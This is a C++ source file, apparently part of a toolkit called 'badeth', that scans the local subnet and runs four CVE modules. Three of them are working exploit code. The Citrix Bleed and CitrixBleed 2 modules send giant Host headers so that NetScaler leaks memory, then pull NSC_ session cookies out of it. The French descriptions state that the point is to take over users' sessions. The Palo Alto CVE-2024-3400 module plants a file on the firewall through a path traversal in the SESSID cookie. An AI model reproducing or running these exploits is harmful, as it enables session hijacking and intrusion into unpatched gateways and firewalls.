/*
 * SPDX-License-Identifier: MIT
 */

#include "cve_attacks.h"

#include "http_probe.h"
#include "logger.h"
#include "raw_socket.h"

#include <algorithm>
#include <cctype>
#include <chrono>
#include <cstdlib>
#include <cstring>
#include <random>
#include <string>
#include <thread>
#include <unordered_map>
#include <vector>

namespace badeth {
using namespace probes;

namespace {

AttackInfo make_info(const char* id,
                     const char* name,
                     const char* description,
                     const char* impact,
                     const char* detail,
                     const char* cve,
                     AttackCategory category,
                     const char* requires,
                     bool default_attack) {
    AttackInfo info;
    info.id = id;
    info.name = name;
    info.description = description;
    info.impact = impact;
    info.detail = detail;
    info.cve = cve;
    info.category = category;
    info.requires = requires;
    info.default_attack = default_attack;
    return info;
}

// ---------------------------------------------------------------------------
// Network helpers.
// ---------------------------------------------------------------------------

bool interface_has_ipv4(const std::string& interface_name, std::string& ipv4_out) {
    ifaddrs* addresses = nullptr;
    if (getifaddrs(&addresses) != 0) {
        return false;
    }
    bool found = false;
    for (auto* address = addresses; address; address = address->ifa_next) {
        if (!address->ifa_addr || address->ifa_addr->sa_family != AF_INET) {
            continue;
        }
        if (interface_name != address->ifa_name) {
            continue;
        }
        char buffer[INET_ADDRSTRLEN] = {0};
        auto* sin = reinterpret_cast<sockaddr_in*>(address->ifa_addr);
        if (inet_ntop(AF_INET, &sin->sin_addr, buffer, sizeof(buffer))) {
            ipv4_out = buffer;
            found = true;
            break;
        }
    }
    freeifaddrs(addresses);
    return found;
}

// Makes sure the interface has an IPv4 address so probes can be sent.
std::string ensure_ipv4(AttackContext& context) {
    std::string ipv4;
    if (interface_has_ipv4(context.interface_name(), ipv4)) {
        return ipv4;
    }
    run_ip_command("ip addr replace 10.42.0.1/24 dev " + context.interface_name());
    context.sleep_ms(500);
    if (interface_has_ipv4(context.interface_name(), ipv4)) {
        context.log("assigned 10.42.0.1/24 to " + context.interface_name());
    }
    return ipv4;
}

// /24 base address (network order) of an IPv4 string, or 0.
// inet_addr stores network order in memory; on little-endian hosts the FIRST
// octet is the most significant byte, so mask with 0x00FFFFFF to keep it.
uint32_t subnet_base(const std::string& ipv4) {
    const uint32_t address = inet_addr(ipv4.c_str());
    if (address == INADDR_NONE) {
        return 0;
    }
    return address & 0x00FFFFFFU;
}

std::string host_at(uint32_t base_network_order, int last_octet) {
    uint32_t net = base_network_order;
    reinterpret_cast<uint8_t*>(&net)[3] = static_cast<uint8_t>(last_octet);
    char buffer[INET_ADDRSTRLEN] = {0};
    inet_ntop(AF_INET, &net, buffer, sizeof(buffer));
    return buffer;
}

struct ProbeResult {
    std::string host;
    bool open{false};
};

// Parallel TCP port scan of one /24. Calls on_open for every open port.
void sweep_subnet(uint32_t base,
                  int port,
                  int timeout_ms,
                  const std::function<void(const std::string&)>& on_open,
                  const std::function<bool()>& cancelled,
                  std::function<void(std::string)> log) {
    struct Pending {
        int fd;
        std::string host;
    };
    std::vector<Pending> pending;
    pending.reserve(254);

    for (int octet = 1; octet <= 254 && !cancelled(); ++octet) {
        const std::string host = host_at(base, octet);
        const int fd = ::socket(AF_INET, SOCK_STREAM, 0);
        if (fd < 0) {
            continue;
        }
        int flags = ::fcntl(fd, F_GETFL, 0);
        ::fcntl(fd, F_SETFL, flags | O_NONBLOCK);
        int one = 1;
        ::setsockopt(fd, SOL_SOCKET, SO_REUSEADDR, &one, sizeof(one));

        sockaddr_in address{};
        address.sin_family = AF_INET;
        address.sin_port = htons(static_cast<uint16_t>(port));
        address.sin_addr.s_addr = inet_addr(host.c_str());
        ::connect(fd, reinterpret_cast<sockaddr*>(&address), sizeof(address));
        pending.push_back({fd, host});
    }

    const auto deadline = std::chrono::steady_clock::now() + std::chrono::milliseconds(timeout_ms);
    while (!pending.empty()) {
        if (cancelled()) {
            break;
        }
        const auto remaining = std::chrono::duration_cast<std::chrono::milliseconds>(
            deadline - std::chrono::steady_clock::now());
        if (remaining.count() <= 0) {
            break;
        }
        std::vector<pollfd> descriptors;
        descriptors.reserve(pending.size());
        for (const auto& item : pending) {
            descriptors.push_back({item.fd, POLLOUT, 0});
        }
        const int ready = ::poll(descriptors.data(), descriptors.size(),
                                 static_cast<int>(remaining.count()));
        if (ready < 0) {
            break;
        }
        for (size_t i = 0; i < pending.size();) {
            const short events = descriptors[i].revents;
            if (events & (POLLOUT | POLLERR | POLLHUP)) {
                int error = 0;
                socklen_t error_length = sizeof(error);
                ::getsockopt(pending[i].fd, SOL_SOCKET, SO_ERROR, &error, &error_length);
                if (error == 0) {
                    on_open(pending[i].host);
                }
                ::close(pending[i].fd);
                pending[i] = pending.back();
                pending.pop_back();
            }
            else {
                ++i;
            }
        }
    }
    for (auto& item : pending) {
        ::close(item.fd);
    }
    (void)log;
}

// ---------------------------------------------------------------------------
// Minimal HTTP/1.1 client (plain or TLS), no dependencies beyond sockets.
// ---------------------------------------------------------------------------

struct HttpResponse {
    bool ok{false};
    int status{0};
    std::string body;
    std::string error;
};

HttpResponse http_request(const std::string& host,
                          int port,
                          bool use_tls,
                          const std::string& method,
                          const std::string& path,
                          const std::string& host_header,
                          const std::vector<std::pair<std::string, std::string>>& extra_headers,
                          int timeout_ms) {
    HttpResponse result;
    const int fd = ::socket(AF_INET, SOCK_STREAM, 0);
    if (fd < 0) {
        result.error = "socket";
        return result;
    }
    timeval timeout{};
    timeout.tv_sec = timeout_ms / 1000;
    timeout.tv_usec = (timeout_ms % 1000) * 1000;
    ::setsockopt(fd, SOL_SOCKET, SO_RCVTIMEO, &timeout, sizeof(timeout));
    ::setsockopt(fd, SOL_SOCKET, SO_SNDTIMEO, &timeout, sizeof(timeout));

    sockaddr_in address{};
    address.sin_family = AF_INET;
    address.sin_port = htons(static_cast<uint16_t>(port));
    address.sin_addr.s_addr = inet_addr(host.c_str());
    if (::connect(fd, reinterpret_cast<sockaddr*>(&address), sizeof(address)) < 0) {
        result.error = "connect: " + std::string(std::strerror(errno));
        ::close(fd);
        return result;
    }

    SSL_CTX* ssl_context = nullptr;
    SSL* ssl = nullptr;
    auto send_all = [&](const char* data, size_t length) {
        if (ssl) {
            return ::SSL_write(ssl, data, static_cast<int>(length)) > 0;
        }
        return ::send(fd, data, length, 0) == static_cast<ssize_t>(length);
    };

    if (use_tls) {
        ssl_context = SSL_CTX_new(TLS_client_method());
        if (!ssl_context) {
            result.error = "SSL_CTX_new";
            ::close(fd);
            return result;
        }
        SSL_CTX_set_verify(ssl_context, SSL_VERIFY_NONE, nullptr);
        ssl = SSL_new(ssl_context);
        SSL_set_fd(ssl, fd);
        SSL_set_tlsext_host_name(ssl, host.c_str());
        if (SSL_connect(ssl) != 1) {
            result.error = "SSL_connect";
            SSL_shutdown(ssl);
            SSL_free(ssl);
            SSL_CTX_free(ssl_context);
            ::close(fd);
            return result;
        }
    }

    std::string request = method + " " + path + " HTTP/1.1\r\n" +
                          "Host: " + host_header + "\r\n" +
                          "User-Agent: BadEthChpo/1.1\r\n" +
                          "Connection: close\r\n";
    for (const auto& header : extra_headers) {
        request += header.first + ": " + header.second + "\r\n";
    }
    request += "\r\n";
    if (!send_all(request.data(), request.size())) {
        result.error = "send";
    }

    // Read the whole response.
    std::string response;
    char buffer[4096];
    while (true) {
        const ssize_t received = ssl ? ::SSL_read(ssl, buffer, sizeof(buffer))
                                     : ::recv(fd, buffer, sizeof(buffer), 0);
        if (received <= 0) {
            break;
        }
        response.append(buffer, static_cast<size_t>(received));
        if (response.size() > 4 * 1024 * 1024) {
            break; // cap huge memory dumps
        }
    }

    if (ssl) {
        SSL_shutdown(ssl);
        SSL_free(ssl);
        SSL_CTX_free(ssl_context);
    }
    ::close(fd);

    if (response.empty()) {
        result.error = result.error.empty() ? "empty response" : result.error;
        return result;
    }
    // Parse status line.
    const size_t status_start = response.find(' ') + 1;
    const size_t status_end = response.find(' ', status_start);
    if (status_start == std::string::npos || status_end == std::string::npos) {
        result.error = "bad status line";
        return result;
    }
    result.status = std::atoi(response.substr(status_start, status_end - status_start).c_str());
    const size_t header_end = response.find("\r\n\r\n");
    result.body = header_end == std::string::npos ? std::string()
                                                   : response.substr(header_end + 4);
    result.ok = true;
    return result;
}

std::string giant_host(size_t length) {
    return std::string(length, 'a');
}

// Finds NSC_* cookie values inside a raw memory dump.
std::vector<std::string> find_nsc_cookies(const std::string& data) {
    std::vector<std::string> cookies;
    const std::string needle = "NSC_";
    size_t position = 0;
    while (cookies.size() < 5) {
        position = data.find(needle, position);
        if (position == std::string::npos) {
            break;
        }
        size_t end = position;
        while (end < data.size() &&
               (std::isalnum(static_cast<unsigned char>(data[end])) || data[end] == '_' ||
                data[end] == '=' || data[end] == '.' || data[end] == '-' || data[end] == ';')) {
            ++end;
            if (end > position && data[end - 1] == ';') {
                break;
            }
        }
        cookies.push_back(data.substr(position, end - position));
        position = end + 1;
    }
    return cookies;
}

// Forward declarations of the info objects (defined after the attacks).
const AttackInfo& regresshion_info();
const AttackInfo& citrix_bleed_info();
const AttackInfo& citrixbleed2_info();
const AttackInfo& palo_alto_info();

// ---------------------------------------------------------------------------
// CVE-2024-6387 regreSSHion.
// ---------------------------------------------------------------------------

struct SshVersion {
    int major = 0;
    int minor = 0;
    int patch = 0;
    bool valid = false;
};

SshVersion parse_ssh_version(const std::string& banner) {
    SshVersion version;
    const size_t marker = banner.find("OpenSSH_");
    if (marker == std::string::npos) {
        return version;
    }
    int values[3] = {0, 0, 0};
    const int found = std::sscanf(banner.c_str() + marker + 8, "%d.%dp%d", &values[0], &values[1],
                                  &values[2]);
    if (found >= 2) {
        version.major = values[0];
        version.minor = values[1];
        version.patch = found >= 3 ? values[2] : 0;
        version.valid = true;
    }
    return version;
}

bool regresshion_vulnerable(const SshVersion& version) {
    // CVE-2024-6387: OpenSSH 8.5p1 through 9.7p1 on glibc systems.
    if (!version.valid) {
        return false;
    }
    const auto compare = [&](int major, int minor, int patch) {
        if (version.major != major) {
            return version.major < major;
        }
        if (version.minor != minor) {
            return version.minor < minor;
        }
        return version.patch < patch;
    };
    return !compare(8, 5, 0) && compare(9, 8, 0);
}

class RegresshionAttack : public Attack {
public:
    const AttackInfo& info() const override { return regresshion_info(); }

    void run(AttackContext& context) override {
        const std::string ipv4 = ensure_ipv4(context);
        if (ipv4.empty()) {
            context.log("regreSSHion: no IPv4 on interface");
            return;
        }
        const uint32_t base = subnet_base(ipv4);
        context.log("regreSSHion: scanning " + ipv4.substr(0, ipv4.size() - 1) + "x:22");

        int checked = 0;
        int vulnerable = 0;
        sweep_subnet(base, 22, 400,
                     [&](const std::string& host) {
                         checked++;
                         const auto banner = read_ssh_banner(host, 22, 800);
                         const SshVersion version = parse_ssh_version(banner);
                         if (!version.valid) {
                             context.log("regreSSHion: " + host + " no OpenSSH banner");
                             return;
                         }
                         char version_text[32];
                         std::snprintf(version_text, sizeof(version_text), "%d.%dp%d",
                                       version.major, version.minor, version.patch);
                         if (regresshion_vulnerable(version)) {
                             vulnerable++;
                             context.log("regreSSHion: " + host + " OpenSSH " + version_text +
                                         " VULNERABLE (8.5p1-9.7p1)");
                         }
                         else {
                             context.log("regreSSHion: " + host + " OpenSSH " + version_text +
                                         " not in vulnerable range");
                         }
                     },
                     [&]() { return context.cancelled(); },
                     [&](std::string) {});

        context.log("regreSSHion: done, " + std::to_string(vulnerable) + "/" +
                    std::to_string(checked) + " hosts vulnerable");
    }

private:
    static std::string read_ssh_banner(const std::string& host, int port, int timeout_ms) {
        const int fd = ::socket(AF_INET, SOCK_STREAM, 0);
        if (fd < 0) {
            return {};
        }
        timeval timeout{};
        timeout.tv_sec = timeout_ms / 1000;
        timeout.tv_usec = (timeout_ms % 1000) * 1000;
        ::setsockopt(fd, SOL_SOCKET, SO_RCVTIMEO, &timeout, sizeof(timeout));
        sockaddr_in address{};
        address.sin_family = AF_INET;
        address.sin_port = htons(static_cast<uint16_t>(port));
        address.sin_addr.s_addr = inet_addr(host.c_str());
        std::string banner;
        if (::connect(fd, reinterpret_cast<sockaddr*>(&address), sizeof(address)) == 0) {
            char buffer[256];
            const ssize_t received = ::recv(fd, buffer, sizeof(buffer) - 1, 0);
            if (received > 0) {
                buffer[received] = 0;
                banner = buffer;
            }
        }
        ::close(fd);
        return banner;
    }
};

// ---------------------------------------------------------------------------
// CVE-2023-4966 Citrix Bleed.
// ---------------------------------------------------------------------------

class CitrixBleedAttack : public Attack {
public:
    const AttackInfo& info() const override { return citrix_bleed_info(); }

    void run(AttackContext& context) override {
        const std::string ipv4 = ensure_ipv4(context);
        if (ipv4.empty()) {
            context.log("citrix-bleed: no IPv4 on interface");
            return;
        }
        const uint32_t base = subnet_base(ipv4);
        context.log("citrix-bleed: scanning :443/:80 for NetScaler");

        int confirmed = 0;
        const auto probe = [&](int port, bool tls, const std::string& host) {
            const auto response = http_request(host, port, tls, "GET",
                                               "/oauth/idp/.well-known/openid-configuration",
                                               giant_host(24576), {}, 3000);
            if (!response.ok) {
                return;
            }
            if (response.status == 200 && response.body.size() > 131050) {
                confirmed++;
                const std::string memory = response.body.substr(131050);
                const auto cookies = find_nsc_cookies(memory);
                context.log("citrix-bleed: " + host + ":" + std::to_string(port) +
                            " VULNERABLE, " + std::to_string(memory.size()) +
                            " bytes leaked" +
                            (cookies.empty() ? "" : ", cookies: " + cookies[0]));
            }
            else if (response.status == 200) {
                context.log("citrix-bleed: " + host + ":" + std::to_string(port) +
                            " responded 200, no memory leak (" +
                            std::to_string(response.body.size()) + " bytes)");
            }
        };

        for (const int port : {443, 80}) {
            sweep_subnet(base, port, 400,
                         [&](const std::string& host) { probe(port, port == 443, host); },
                         [&]() { return context.cancelled(); },
                         [&](std::string) {});
        }
        context.log("citrix-bleed: done, " + std::to_string(confirmed) + " vulnerable hosts");
    }
};

// ---------------------------------------------------------------------------
// CVE-2025-5777 CitrixBleed 2.
// ---------------------------------------------------------------------------

class CitrixBleed2Attack : public Attack {
public:
    const AttackInfo& info() const override { return citrixbleed2_info(); }

    void run(AttackContext& context) override {
        const std::string ipv4 = ensure_ipv4(context);
        if (ipv4.empty()) {
            context.log("citrixbleed2: no IPv4 on interface");
            return;
        }
        const uint32_t base = subnet_base(ipv4);
        context.log("citrixbleed2: scanning :443 for NetScaler (giant Host header)");

        int confirmed = 0;
        sweep_subnet(base, 443, 400,
                     [&](const std::string& host) {
                         const auto response = http_request(
                             host, 443, true, "GET", "/nf/auth/startwebview.do",
                             giant_host(0x6000), {}, 3000);
                         if (!response.ok) {
                             return;
                         }
                         const auto cookies = find_nsc_cookies(response.body);
                         if (!cookies.empty()) {
                             confirmed++;
                             context.log("citrixbleed2: " + host + " VULNERABLE, leaked: " +
                                         cookies[0]);
                         }
                         else if (response.status == 200 && response.body.size() > 4096) {
                             context.log("citrixbleed2: " + host + " big response (" +
                                         std::to_string(response.body.size()) +
                                         " bytes), no NSC cookie found");
                         }
                     },
                     [&]() { return context.cancelled(); },
                     [&](std::string) {});
        context.log("citrixbleed2: done, " + std::to_string(confirmed) + " vulnerable hosts");
    }
};

// ---------------------------------------------------------------------------
// CVE-2024-3400 Palo Alto GlobalProtect.
// ---------------------------------------------------------------------------

class PaloAlto3400Attack : public Attack {
public:
    const AttackInfo& info() const override { return palo_alto_info(); }

    void run(AttackContext& context) override {
        const std::string ipv4 = ensure_ipv4(context);
        if (ipv4.empty()) {
            context.log("palo-alto-3400: no IPv4 on interface");
            return;
        }
        const uint32_t base = subnet_base(ipv4);
        context.log("palo-alto-3400: scanning :443/:80 for GlobalProtect");

        std::mt19937 rng{std::random_device{}()};
        int confirmed = 0;
        const auto probe = [&](int port, bool tls, const std::string& host) {
            char name_buffer[24];
            std::snprintf(name_buffer, sizeof(name_buffer), "badeth%08x.txt", static_cast<unsigned>(rng()));
            const std::string file_name = name_buffer;

            // Step 1: create a file through the SESSID path traversal.
            const auto create = http_request(
                host, port, tls, "POST", "/ssl-vpn/hipreport.esp", host,
                {{"Cookie", "SESSID=/../../../global-protect/portal/images/" + file_name + ";"},
                 {"Content-Type", "application/x-www-form-urlencoded"}},
                3000);
            if (!create.ok) {
                return;
            }
            // Step 2: fetch it back. 403 (exists, access denied) or 200 = the
            // file was created => command injection works. 404 = not vulnerable.
            const auto fetch = http_request(host, port, tls, "GET",
                                            "/global-protect/portal/images/" + file_name,
                                            host, {}, 3000);
            if (!fetch.ok) {
                return;
            }
            if (fetch.status == 200 || fetch.status == 403) {
                confirmed++;
                context.log("palo-alto-3400: " + host + ":" + std::to_string(port) +
                            " VULNERABLE (file created, HTTP " + std::to_string(fetch.status) + ")");
            }
            else if (fetch.status == 404) {
                context.log("palo-alto-3400: " + host + ":" + std::to_string(port) +
                            " GlobalProtect-like but file not created (404)");
            }
        };

        for (const int port : {443, 80}) {
            sweep_subnet(base, port, 400,
                         [&](const std::string& host) { probe(port, port == 443, host); },
                         [&]() { return context.cancelled(); },
                         [&](std::string) {});
        }
        context.log("palo-alto-3400: done, " + std::to_string(confirmed) + " vulnerable hosts");
    }
};

const AttackInfo& regresshion_info() {
    static const AttackInfo info = make_info(
        "regresshion", "regreSSHion",
        "Trouve les serveurs SSH vulnerables du reseau.",
        "On detecte les serveurs SSH ages (OpenSSH 8.5 a 9.7): ce sont les portes entrees preferees des attaquants.",
        "On scanne le reseau local, on lit la banniere SSH de chaque serveur et on verdict: "
        "vulnerable (8.5p1-9.7p1 sur glibc) ou non. CVE-2024-6387, la faille qui rouvrait la porte "
        "fermee depuis 2006.",
        "CVE-2024-6387", AttackCategory::Cve,
        "serveurs SSH OpenSSH 8.5p1-9.7p1 sur glibc", false);
    return info;
}

const AttackInfo& citrix_bleed_info() {
    static const AttackInfo info = make_info(
        "citrix-bleed", "Citrix Bleed",
        "On vole les jetons de session des passerelles Citrix.",
        "Acces aux sessions utilisateur sans mot de passe: on continue la session volee meme apres changement de mot de passe.",
        "Une requete avec un enorme en-tete Host force NetScaler a deverser sa memoire: les jetons de "
        "session (cookies NSC_) y figurent. Avec le jeton, on reprend la session a la place de l'utilisateur.",
        "CVE-2023-4966", AttackCategory::Cve,
        "Citrix ADC/Gateway (NetScaler) non patche", false);
    return info;
}

const AttackInfo& citrixbleed2_info() {
    static const AttackInfo info = make_info(
        "citrixbleed2", "CitrixBleed 2",
        "Fuite memoire NetScaler: bien au-dela des jetons de session.",
        "Meme attaque que Citrix Bleed mais la fuite expose plus de donnees memoire (donc plus d'infos sensibles).",
        "Le correctif de Citrix Bleed 2 etait inefficace: la meme technique (Host enorme sur "
        "/nf/auth/startwebview.do) deverse toujours la memoire. CVE-2025-5777.",
        "CVE-2025-5777", AttackCategory::Cve,
        "Citrix ADC/Gateway 13.x/14.x non patches", false);
    return info;
}

const AttackInfo& palo_alto_info() {
    static const AttackInfo info = make_info(
        "palo-alto-3400", "Palo Alto 3400",
        "On prouve qu'on execute des commandes sur le firewall.",
        "Les firewalls Palo Alto GlobalProtect non patches acceptent nos commandes: preuve par creation de fichier.",
        "On injecte une commande via le cookie SESSID: le firewall cree un fichier a l'endroit de notre "
        "choix. On le recuperne ensuite par HTTP: s'il existe, l'injection a fonctionne. CVE-2024-3400.",
        "CVE-2024-3400", AttackCategory::Cve,
        "PAN-OS GlobalProtect non patches", false);
    return info;
}

} // namespace

const std::vector<AttackEntry>& cve_attack_entries() {
    static const std::vector<AttackEntry> entries = {
        {regresshion_info(), &create_regresshion_attack},
        {citrix_bleed_info(), &create_citrix_bleed_attack},
        {citrixbleed2_info(), &create_citrixbleed2_attack},
        {palo_alto_info(), &create_palo_alto_3400_attack},
    };
    return entries;
}

std::unique_ptr<Attack> create_regresshion_attack() { return std::make_unique<RegresshionAttack>(); }
std::unique_ptr<Attack> create_citrix_bleed_attack() { return std::make_unique<CitrixBleedAttack>(); }
std::unique_ptr<Attack> create_citrixbleed2_attack() { return std::make_unique<CitrixBleed2Attack>(); }
std::unique_ptr<Attack> create_palo_alto_3400_attack() { return std::make_unique<PaloAlto3400Attack>(); }

} // namespace badeth